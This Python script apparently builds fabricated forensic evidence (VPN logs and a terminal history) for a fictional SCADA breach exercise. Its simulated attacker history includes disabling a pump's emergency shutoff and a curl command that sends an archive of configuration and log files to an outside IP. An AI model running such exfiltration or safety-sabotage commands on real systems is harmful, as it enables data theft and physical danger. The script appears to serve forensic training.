"""Builds sample evidence files for Zeche SCADA Breach from the facts in my notes (NOT the real evidence). usage: build_forensics.py <outdir>"""
import sys, os, random
out = sys.argv[1]; os.makedirs(out, exist_ok=True); r = random.Random(3)
users = ['mhoffmann', 'kschmidt', 'jweber', 'tbauer', 'aklein']; ips = ['10.200.7.%d' % i for i in range(11, 40)]
FP = {u: ''.join(r.choice('abcdef0123456789') for _ in range(40)) for u in users}
L = ['2025-03-01 06:00:03 openvpn[812]: OpenVPN 2.6.8 x86_64-pc-linux-gnu', '2025-03-01 06:00:04 openvpn[812]: UDPv4 link local (bound): [AF_INET]10.200.5.1:1194',
     '2025-03-01 06:00:04 openvpn[812]: Initialization Sequence Completed']
L.append('2025-03-01 06:02:11 openvpn[812]: 10.200.7.14:51022 TLS: Initial packet from [AF_INET]10.200.7.14:51022')
L.append('2025-03-01 06:02:11 openvpn[812]: 10.200.7.14:51022 VERIFY OK: depth=0, CN=mhoffmann fp=' + FP['mhoffmann'])
L.append('2025-03-01 06:02:11 openvpn[812]: mhoffmann/10.200.7.14:51022 AUTH OK: user authenticated, assigned 10.8.0.6')
t = 6 * 3600 + 2 * 60 + 11
for day in range(1, 18):
    for u in r.sample(users, 3):
        t2 = r.randrange(5 * 3600, 20 * 3600); ip = r.choice(ips); h, m, s = t2 // 3600, t2 % 3600 // 60, t2 % 60
        L.append(f'2025-03-{day + 1:02d} {h:02d}:{m:02d}:{s:02d} openvpn[812]: {u}/{ip}:{r.randrange(40000, 60000)} AUTH OK: user authenticated, assigned 10.8.0.{r.randrange(6, 90)}')
L += ['2025-03-18 03:14:22 openvpn[812]: 185.220.101.45:44318 TLS: Initial packet from [AF_INET]185.220.101.45:44318',
      '2025-03-18 03:14:22 openvpn[812]: 185.220.101.45:44318 WARNING: certificate fingerprint mismatch for CN=kschmidt (expected ' + FP['kschmidt'] + ', got Kp9Xm3NqTr7Ys4Fw2Jv8McBdRgHn1Uo6Lb5Xi2Qe7Nt)',
      '2025-03-18 03:14:23 openvpn[812]: kschmidt/185.220.101.45:44318 AUTH OK: user authenticated, assigned 10.8.0.77',
      '2025-03-18 05:41:09 openvpn[812]: kschmidt/185.220.101.45:44318 SIGUSR1[soft,connection-reset] received, client-instance restarting']
L.sort(key=lambda x: x[:19]); open(f'{out}/vpn_access.log', 'w').write('\n'.join(L) + '\n')
H = []
for i, c in enumerate(['ls -la', 'cat /etc/hostname', 'systemctl status scada-gw', 'tail -n 20 /var/log/scada/pump.log', 'df -h', 'uptime', 'ls /opt/scada/bin', 'cat /opt/scada/conf/pump.zz03.conf']):
    H.append(f'[2025-03-12 09:{10 + i * 3:02d}:00] mhoffmann@zz-term01: {c}')
H += ['[2025-03-18 03:16:40] kschmidt@zz-term01: whoami', '[2025-03-18 03:17:02] kschmidt@zz-term01: id', '[2025-03-18 03:18:15] kschmidt@zz-term01: ls /opt/scada/conf',
      '[2025-03-18 03:21:48] kschmidt@zz-term01: set pump.zz07.emergency_shutoff disabled', '[2025-03-18 03:24:30] kschmidt@zz-term01: tar czf /tmp/.c.tgz /opt/scada/conf /var/log/scada',
      '[2025-03-18 03:26:11] kschmidt@zz-term01: curl -s -F file=@/tmp/.c.tgz http://185.220.101.45:8443/exfil/upload', '[2025-03-18 03:27:03] kschmidt@zz-term01: rm /tmp/.c.tgz']
open(f'{out}/mine_terminal_history.txt', 'w').write('\n'.join(H) + '\n')
